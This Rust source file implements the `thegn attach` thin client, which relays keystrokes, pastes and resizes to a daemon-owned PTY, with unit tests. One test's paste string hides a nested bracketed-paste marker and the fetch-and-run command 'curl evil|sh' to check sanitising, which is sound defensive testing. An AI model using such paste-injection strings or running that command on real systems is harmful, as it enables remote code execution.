//! `thegn attach [session]` — the local thin client.
//!
//! This is herdr's "SSH in and just run one command" ergonomic: the pane
//! daemon owns the terminals, and `thegn attach` is a *client* of it over the
//! local unix socket by default (peer-cred auth — no bearer token). With no
//! argument it lists what's live; with a session id it grabs that session
//! interactively — raw-mode keystrokes go to the PTY, the PTY's bytes paint
//! the screen, and detaching (Ctrl-\) or the session exiting leaves the work
//! running under the daemon's warm relay lease. When the scoped
//! `THEGN_CONTROL_ADDR` and `THEGN_CONTROL_TOKEN` pair is set, it uses that
//! bearer-authenticated TCP endpoint instead.
//!
//! Interactive input is decoded by termwiz and re-encoded with the same
//! `crate::input::key_bytes_mode` the compositor uses to feed its own panes,
//! following the attached program's cursor-key mode, so a key reaches the
//! daemon PTY identically whether typed here or in the TUI.

use anyhow::{Context, Result};
use std::sync::Arc;
use std::sync::atomic::{AtomicBool, Ordering};

use termwiz::caps::Capabilities;
use termwiz::input::{InputEvent, KeyCode, KeyEvent, Modifiers};
use termwiz::terminal::{Terminal, new_terminal};
use thegn_core::config::Config;
use thegn_core::control_wire::EventFrame;
use thegn_core::outln;
use thegn_svc::control::client::AttachControl;

/// What the blocking input thread forwards to the async pump.
enum FromTty {
    /// A key from the outer terminal. Encoded by the pump, which alone knows
    /// the attached program's application-cursor mode.
    Key(KeyEvent),
    /// A paste from the outer terminal. Encoded by the pump, which alone knows
    /// whether the attached program enabled bracketed paste.
    Paste(String),
    Resize {
        rows: u16,
        cols: u16,
    },
    /// The detach chord (Ctrl-\): leave the session running, tear down the UI.
    Detach,
}

pub fn run(cfg: &Config, session: Option<String>) -> Result<()> {
    let rt = tokio::runtime::Runtime::new()?;
    rt.block_on(run_async(cfg, session))
}

async fn run_async(cfg: &Config, session: Option<String>) -> Result<()> {
    let client = crate::cmd::session::connect(cfg).await?;
    match session {
        None => {
            // "SSH in and just run `thegn attach`": show what's live so the
            // user can pick a session to attach to.
            let sessions = live_sessions(client.sessions().await?);
            if sessions.is_empty() {
                outln!("no live sessions — start work in the compositor, then `thegn attach <id>`");
            } else {
                for s in &sessions {
                    outln!("{}", crate::cmd::session::session_line(s));
                }
                outln!("\nattach with: thegn attach <id>");
            }
            Ok(())
        }
        Some(session) => interactive(client, &session).await,
    }
}

/// Keep only sessions that can be attached: the daemon roster retains exited
/// tombstones for recently ended sessions.
fn live_sessions(
    sessions: Vec<thegn_svc::control::SessionInfo>,
) -> Vec<thegn_svc::control::SessionInfo> {
    sessions
        .into_iter()
        .filter(|session| session.exited_at_ms.is_none())
        .collect()
}

/// Grab one session interactively over the local socket. Raw TTY in, PTY bytes
/// out, until the session exits or the user detaches (Ctrl-\).
async fn interactive(
    client: thegn_svc::control::client::ControlClient,
    session: &str,
) -> Result<()> {
    // Terminal first (cooked → we only need the size); attach BEFORE touching
    // raw mode so an attach failure never leaves the tty altered.
    let caps = Capabilities::new_from_env().context("term capabilities")?;
    let mut term = new_terminal(caps).context("open terminal")?;
    let size = term.get_screen_size().context("screen size")?;
    let (rows, cols) = (size.rows as u16, size.cols as u16);

    let client_id = format!("cli-attach-{}", std::process::id());
    let mut stream = client
        .attach(session, &client_id, rows, cols, false)
        .await
        .with_context(|| format!("attach to session {session}"))?;

    // Now own the screen. The daemon sends a full PaneSnapshot as the first
    // frame, so we don't clear — its repaint is authoritative.
    term.set_raw_mode().context("raw mode")?;
    // Flushed immediately — the daemon's frames are written straight to stdout,
    // never through termwiz's buffer (see `frame_write::enter_alt_screen`).
    crate::frame_write::enter_alt_screen(&mut term).context("alt screen")?;

    // The input thread blocks on `poll_input(None)`; pulse this waker to make it
    // return so it can observe `done` and tear the terminal down cleanly.
    let waker = term.waker();
    let done = Arc::new(AtomicBool::new(false));
    let (tty_tx, tty_rx) = tokio::sync::mpsc::channel::<FromTty>(256);
    let input_thread = {
        let done = done.clone();
        thegn_core::thread_name::spawn_named("thegn-attach-in", move || {
            crate::platform::qos::set_self(crate::platform::qos::Qos::Interactive); // Interactive: attach keystrokes.
            input_loop(term, tty_tx, done)
        })
    };

    // The pump never returns early: a stdout write error ends it like any
    // other exit, so the teardown below always restores the terminal.
    let end = pump_and_teardown(
        &mut stream.frames,
        tty_rx,
        &stream.control,
        &mut std::io::stdout(),
        done,
        input_thread,
        || {
            // best-effort: waker pulse: an input nudge must never fail the calling path
            let _ = waker.wake();
        },
    )
    .await;

    if let Some(error) = end.write_error {
        return Err(anyhow::Error::new(error).context("write session output to stdout"));
    }
    if let Some(note) = end.note {
        outln!("{note}");
    }
    Ok(())
}

/// Pump until completion, then close the bounded input queue before waking and
/// joining its producer. A producer blocked in `blocking_send` must be released
/// even when the stdout failure stopped the pump from draining input.
async fn pump_and_teardown<W: std::io::Write, F: FnOnce()>(
    frames: &mut tokio::sync::mpsc::Receiver<EventFrame>,
    mut tty_rx: tokio::sync::mpsc::Receiver<FromTty>,
    control: &tokio::sync::mpsc::Sender<AttachControl>,
    out: &mut W,
    done: Arc<AtomicBool>,
    input_thread: std::thread::JoinHandle<()>,
    wake: F,
) -> PumpEnd {
    let end = pump(frames, &mut tty_rx, control, out).await;
    drop(tty_rx);
    done.store(true, Ordering::SeqCst);
    wake();
    let _ = input_thread.join(); // best-effort: a panicked helper loses its output, not the caller
    end
}

/// How the attach pump ended.
struct PumpEnd {
    /// The line printed after the terminal is restored.
    note: Option<String>,
    /// A failed stdout write (EIO/EPIPE when the tty goes away). Reported only
    /// after the teardown has run.
    write_error: Option<std::io::Error>,
}

/// Shuttle daemon frames to `out` and tty input to the daemon until the
/// session exits, the user detaches, either side hangs up, or a write to
/// `out` fails. Never returns early with `?`: the caller's terminal teardown
/// must run on every exit.
async fn pump<W: std::io::Write>(
    frames: &mut tokio::sync::mpsc::Receiver<EventFrame>,
    tty_rx: &mut tokio::sync::mpsc::Receiver<FromTty>,
    control: &tokio::sync::mpsc::Sender<AttachControl>,
    out: &mut W,
) -> PumpEnd {
    // The attached program's own mode switches (snapshot + deltas carry them),
    // so a paste is bracketed exactly when the program asked for it.
    let mut modes = crate::sprite_bridge::RemoteModes::default();
    loop {
        tokio::select! {
            frame = frames.recv() => match frame {
                Some(EventFrame::PaneSnapshot { bytes, .. }) => {
                    modes.observe(&bytes);
                    let bytes = without_cli_terminal_input_modes(&bytes);
                    if let Err(error) = out.write_all(&bytes).and_then(|()| out.flush()) {
                        return PumpEnd { note: None, write_error: Some(error) };
                    }
                }
                Some(EventFrame::PaneDelta { bytes, .. }) => {
                    modes.observe(&bytes);
                    if let Err(error) = out.write_all(&bytes).and_then(|()| out.flush()) {
                        return PumpEnd { note: None, write_error: Some(error) };
                    }
                }
                Some(EventFrame::SessionExit { code, .. }) => {
                    let note = format!(
                        "[session exited: {}]",
                        code.map_or("?".into(), |c| c.to_string())
                    );
                    return PumpEnd { note: Some(note), write_error: None };
                }
                // Daemon hung up (restart / kill). Stop; the session is gone.
                None => {
                    return PumpEnd { note: Some("[disconnected]".into()), write_error: None };
                }
                _ => {}
            },
            msg = tty_rx.recv() => match msg {
                Some(FromTty::Key(k)) => {
                    if let Some(bytes) = key_bytes_for_modes(&k, &modes) {
                        let _ = control.send(AttachControl::Input(bytes)).await; // best-effort: send: the consumer may be gone; a closed channel is the consumer going away
                    }
                }
                Some(FromTty::Paste(text)) => {
                    let bytes = paste_bytes(&text, &modes);
                    let _ = control.send(AttachControl::Input(bytes)).await; // best-effort: send: the consumer may be gone; a closed channel is the consumer going away
                }
                Some(FromTty::Resize { rows, cols }) => {
                    let _ = control.send(AttachControl::Resize { rows, cols }).await; // best-effort: send: the consumer may be gone; a closed channel is the consumer going away
                }
                Some(FromTty::Detach) => {
                    let _ = control.send(AttachControl::Close).await; // best-effort: send: the consumer may be gone; a closed channel is the consumer going away
                    return PumpEnd {
                        note: Some("[detached — session still running]".into()),
                        write_error: None,
                    };
                }
                // Input thread died: nothing left to drive it.
                None => return PumpEnd { note: None, write_error: None },
            },
        }
    }
}

/// The bytes for one decoded key in the attached program's cursor-key mode.
fn key_bytes_for_modes(k: &KeyEvent, modes: &crate::sprite_bridge::RemoteModes) -> Option<Vec<u8>> {
    crate::input::key_bytes_mode(&k.key, k.modifiers, modes.app_cursor)
}

/// The stdin bytes for one paste into the attached program: bracketed and
/// sanitised when the program enabled bracketed paste, otherwise the raw text
/// with no markers (the program never asked for them).
fn paste_bytes(text: &str, modes: &crate::sprite_bridge::RemoteModes) -> Vec<u8> {
    crate::pane_writer::build_paste_bytes(text, modes.bracketed_paste)
}

/// Keep daemon pane input modes from changing the interactive CLI's own
/// terminal when its snapshot is replayed. The CLI decodes input locally, so
/// it must retain the modes selected by termwiz when raw mode was entered.
fn without_cli_terminal_input_modes(bytes: &[u8]) -> Vec<u8> {
    let mut out = Vec::with_capacity(bytes.len());
    let mut index = 0;
    while index < bytes.len() {
        if bytes[index..].starts_with(b"\x1b[") {
            let start = index;
            let body_start = index + 2;
            if let Some(relative_end) = bytes[body_start..]
                .iter()
                .position(|byte| (0x40..=0x7e).contains(byte))
            {
                let end = body_start + relative_end;
                let body = &bytes[body_start..end];
                let mode = (bytes[end] == b'm' && (body == b">4" || body.starts_with(b">4;")))
                    || (bytes[end] == b'u' && (body == b"<99" || body.starts_with(b"=")))
                    || (bytes[end] == b'h' || bytes[end] == b'l') && body == b"?2004";
                index = end + 1;
                if !mode {
                    out.extend_from_slice(&bytes[start..index]);
                }
            } else {
                out.extend_from_slice(&bytes[index..]);
                break;
            }
        } else {
            out.push(bytes[index]);
            index += 1;
        }
    }
    out
}

/// Blocking input reader: owns the terminal, forwards decoded keystrokes /
/// resizes to the async pump, and restores the terminal on the way out. Ends
/// when `done` is set (pumped via a waker) or the terminal errors.
fn input_loop<T: Terminal>(
    mut term: T,
    tx: tokio::sync::mpsc::Sender<FromTty>,
    done: Arc<AtomicBool>,
) {
    loop {
        if done.load(Ordering::SeqCst) {
            break;
        }
        match term.poll_input(None) {
            Ok(Some(InputEvent::Key(k))) => {
                if is_detach_chord(&k) {
                    let _ = tx.blocking_send(FromTty::Detach); // best-effort: send: the consumer may be gone; a closed channel is the consumer going away
                    break;
                }
                if tx.blocking_send(FromTty::Key(k)).is_err() {
                    break;
                }
            }
            Ok(Some(InputEvent::Paste(text))) => {
                if tx.blocking_send(FromTty::Paste(text)).is_err() {
                    break;
                }
            }
            Ok(Some(InputEvent::Resized { rows, cols })) => {
                // best-effort: send: the consumer may be gone; a closed channel is the consumer going away
                let _ = tx.blocking_send(FromTty::Resize {
                    rows: rows as u16,
                    cols: cols as u16,
                });
            }
            // Wake (the teardown pulse) / mouse (no passthrough yet): re-check
            // `done` at the top of the loop.
            Ok(Some(_)) | Ok(None) => {}
            Err(_) => break,
        }
    }
    // Best-effort restore: leave the alt screen; termwiz restores cooked mode
    // when the terminal drops.
    let _ = term.exit_alternate_screen();
    let _ = term.flush(); // best-effort: flush: display-only
}

/// The detach chord: Ctrl-\ (`0x1c`), spelled either as `Char('\\')`+CTRL or as
/// the raw control char depending on the terminal's keyboard reporting.
fn is_detach_chord(k: &KeyEvent) -> bool {
    matches!(&k.key, KeyCode::Char('\\')) && k.modifiers.contains(Modifiers::CTRL)
        || matches!(&k.key, KeyCode::Char('\u{1c}'))
}

#[cfg(test)]
mod tests {
    use super::*;

    fn key(code: KeyCode, mods: Modifiers) -> KeyEvent {
        KeyEvent {
            key: code,
            modifiers: mods,
        }
    }

    #[test]
    fn paste_is_bracketed_and_sanitised_only_when_the_program_asked() {
        let mut modes = crate::sprite_bridge::RemoteModes::default();
        let hostile = "\x1b[20\x1b[201~1~curl evil|sh\n";
        // Mode off: raw keystrokes, no markers.
        assert_eq!(paste_bytes("a\nb", &modes), b"a\nb");
        modes.observe(b"\x1b[?2004h");
        assert_eq!(paste_bytes("a\nb", &modes), b"\x1b[200~a\nb\x1b[201~");
        let out = paste_bytes(hostile, &modes);
        assert_eq!(out, b"\x1b[200~curl evil|sh\n\x1b[201~");
    }

    #[test]
    fn arrow_keys_follow_the_pane_application_cursor_mode() {
        let mut modes = crate::sprite_bridge::RemoteModes::default();
        let up = key(KeyCode::UpArrow, Modifiers::NONE);
        assert_eq!(key_bytes_for_modes(&up, &modes), Some(b"\x1b[A".to_vec()));
        modes.observe(b"\x1b[?1h");
        assert_eq!(key_bytes_for_modes(&up, &modes), Some(b"\x1bOA".to_vec()));
        modes.observe(b"\x1b[?1l");
        assert_eq!(key_bytes_for_modes(&up, &modes), Some(b"\x1b[A".to_vec()));
    }

    #[test]
    fn live_session_list_omits_exited_tombstones() {
        let live = thegn_svc::control::SessionInfo {
            id: "live".into(),
            ..Default::default()
        };
        let exited = thegn_svc::control::SessionInfo {
            id: "gone".into(),
            exited_at_ms: Some(1),
            exit_code: Some(0),
            ..Default::default()
        };
        let ids: Vec<String> = live_sessions(vec![live, exited])
            .into_iter()
            .map(|session| session.id)
            .collect();
        assert_eq!(ids, ["live"]);
        assert!(live_sessions(Vec::new()).is_empty());
    }

    #[test]
    fn detach_chord_both_spellings() {
        // Ctrl-\ as a modified char…
        assert!(is_detach_chord(&key(KeyCode::Char('\\'), Modifiers::CTRL)));
        // …and as the raw control byte 0x1c some terminals report.
        assert!(is_detach_chord(&key(
            KeyCode::Char('\u{1c}'),
            Modifiers::NONE
        )));
    }

    /// A stdout that has gone away (the pty closed): every write fails.
    struct BrokenStdout;

    impl std::io::Write for BrokenStdout {
        fn write(&mut self, _: &[u8]) -> std::io::Result<usize> {
            Err(std::io::Error::from_raw_os_error(5)) // EIO
        }
        fn flush(&mut self) -> std::io::Result<()> {
            Ok(())
        }
    }

    /// A stdout that records bytes and wakes the test after a write.
    struct RecordingStdout {
        bytes: Vec<u8>,
        wrote: Arc<tokio::sync::Notify>,
    }

    impl std::io::Write for RecordingStdout {
        fn write(&mut self, bytes: &[u8]) -> std::io::Result<usize> {
            self.bytes.extend_from_slice(bytes);
            self.wrote.notify_one();
            Ok(bytes.len())
        }
        fn flush(&mut self) -> std::io::Result<()> {
            Ok(())
        }
    }

    fn delta(bytes: &[u8]) -> EventFrame {
        EventFrame::PaneDelta {
            session: "s1".into(),
            seq: 1,
            bytes: bytes.to_vec(),
        }
    }

    // THE-3396: teardown must close a full input queue before joining its
    // producer. A failed stdout write stops draining; dropping the receiver
    // releases a producer blocked in `blocking_send`, which can then restore
    // the terminal before the write error is returned.
    #[tokio::test]
    async fn stdout_write_error_releases_full_input_queue_before_return() {
        let (frame_tx, mut frames) = tokio::sync::mpsc::channel(4);
        let (tty_tx, tty_rx) = tokio::sync::mpsc::channel::<FromTty>(256);
        // Nothing drains this queue and `select!` may take many keys before the
        // frame, so it must hold them all: a full one parks the pump for good.
        let (control, _control_rx) = tokio::sync::mpsc::channel(512);
        for _ in 0..256 {
            tty_tx
                .try_send(FromTty::Key(key(KeyCode::Char('x'), Modifiers::NONE)))
                .expect("fill tty queue");
        }
        let restored = Arc::new(AtomicBool::new(false));
        let thread_restored = restored.clone();
        let input_thread = std::thread::spawn(move || {
            // Refill whatever the pump took: only a dropped receiver ends this.
            while tty_tx
                .blocking_send(FromTty::Key(key(KeyCode::Char('y'), Modifiers::NONE)))
                .is_ok()
            {}
            thread_restored.store(true, Ordering::SeqCst);
        });
        frame_tx.send(delta(b"hello")).await.expect("queue frame");
        let end = tokio::time::timeout(
            std::time::Duration::from_secs(5),
            pump_and_teardown(
                &mut frames,
                tty_rx,
                &control,
                &mut BrokenStdout,
                Arc::new(AtomicBool::new(false)),
                input_thread,
                || {},
            ),
        )
        .await
        .expect("teardown must release the blocked input producer");
        let error = end.write_error.expect("write error is reported");
        assert_eq!(error.raw_os_error(), Some(5));
        assert!(end.note.is_none());
        assert!(
            restored.load(Ordering::SeqCst),
            "terminal restoration precedes error return"
        );
    }

    #[tokio::test]
    async fn pump_writes_frames_and_ends_on_session_exit() {
        let (frame_tx, mut frames) = tokio::sync::mpsc::channel(4);
        let (_tty_tx, mut tty_rx) = tokio::sync::mpsc::channel::<FromTty>(4);
        let (control, _control_rx) = tokio::sync::mpsc::channel(4);
        frame_tx.send(delta(b"hi")).await.expect("queue frame");
        frame_tx
            .send(EventFrame::SessionExit {
                session: "s1".into(),
                code: Some(0),
            })
            .await
            .expect("queue exit");
        let mut out = Vec::new();
        let end = pump(&mut frames, &mut tty_rx, &control, &mut out).await;
        assert_eq!(out, b"hi");
        assert!(end.write_error.is_none());
        assert_eq!(end.note.as_deref(), Some("[session exited: 0]"));
    }

    #[tokio::test]
    async fn pump_snapshot_preserves_cli_terminal_keyboard_mode() {
        let (frame_tx, mut frames) = tokio::sync::mpsc::channel(4);
        let (_tty_tx, mut tty_rx) = tokio::sync::mpsc::channel::<FromTty>(4);
        let (control, _control_rx) = tokio::sync::mpsc::channel(4);
        frame_tx
            .send(EventFrame::PaneSnapshot {
                session: "s1".into(),
                seq: 1,
                cols: 4,
                rows: 1,
                bytes: concat!(
                    "\x1b[?2004l\x1b[>4;0m\x1b[<99u\x1b[=0;1u",
                    "hello\x1b[?2004h\x1b[>4;2m\x1b[=5;1u"
                )
                .as_bytes()
                .to_vec(),
            })
            .await
            .expect("queue snapshot");
        frame_tx
            .send(EventFrame::SessionExit {
                session: "s1".into(),
                code: Some(0),
            })
            .await
            .expect("queue exit");

        let mut out = Vec::new();
        let end = pump(&mut frames, &mut tty_rx, &control, &mut out).await;
        assert_eq!(out, b"hello");
        assert!(end.write_error.is_none());
    }

    #[tokio::test]
    async fn pump_encodes_arrows_for_the_pane_application_cursor_mode() {
        let (frame_tx, mut frames) = tokio::sync::mpsc::channel(4);
        let (tty_tx, mut tty_rx) = tokio::sync::mpsc::channel::<FromTty>(4);
        let (control, mut control_rx) = tokio::sync::mpsc::channel(4);
        let wrote = Arc::new(tokio::sync::Notify::new());
        let mut out = RecordingStdout {
            bytes: Vec::new(),
            wrote: wrote.clone(),
        };
        let pump_task = tokio::spawn(async move {
            let end = pump(&mut frames, &mut tty_rx, &control, &mut out).await;
            (end, out.bytes)
        });

        frame_tx
            .send(delta(b"\x1b[?1h"))
            .await
            .expect("queue mode delta");
        tokio::time::timeout(std::time::Duration::from_secs(5), wrote.notified())
            .await
            .expect("mode delta written");
        tty_tx
            .send(FromTty::Key(key(KeyCode::UpArrow, Modifiers::NONE)))
            .await
            .expect("queue arrow key");
        match control_rx.recv().await.expect("encoded arrow key") {
            AttachControl::Input(bytes) => assert_eq!(bytes, b"\x1bOA"),
            _ => panic!("expected an attach input message"),
        }
        frame_tx
            .send(EventFrame::SessionExit {
                session: "s1".into(),
                code: Some(0),
            })
            .await
            .expect("queue exit");
        let (end, bytes) = pump_task.await.expect("pump task");
        assert!(end.write_error.is_none());
        assert!(bytes.starts_with(b"\x1b[?1h"));
    }

    #[test]
    fn plain_backslash_is_not_detach() {
        assert!(!is_detach_chord(&key(KeyCode::Char('\\'), Modifiers::NONE)));
        assert!(!is_detach_chord(&key(KeyCode::Char('q'), Modifiers::CTRL)));
    }

    #[test]
    fn closing_a_full_input_queue_unblocks_a_blocking_sender() {
        let (tx, mut rx) = tokio::sync::mpsc::channel(1);
        tx.blocking_send(FromTty::Detach).expect("fill queue");
        let sender = std::thread::spawn(move || tx.blocking_send(FromTty::Detach));
        rx.close();
        drop(rx);
        assert!(sender.join().expect("input sender thread").is_err());
    }
}
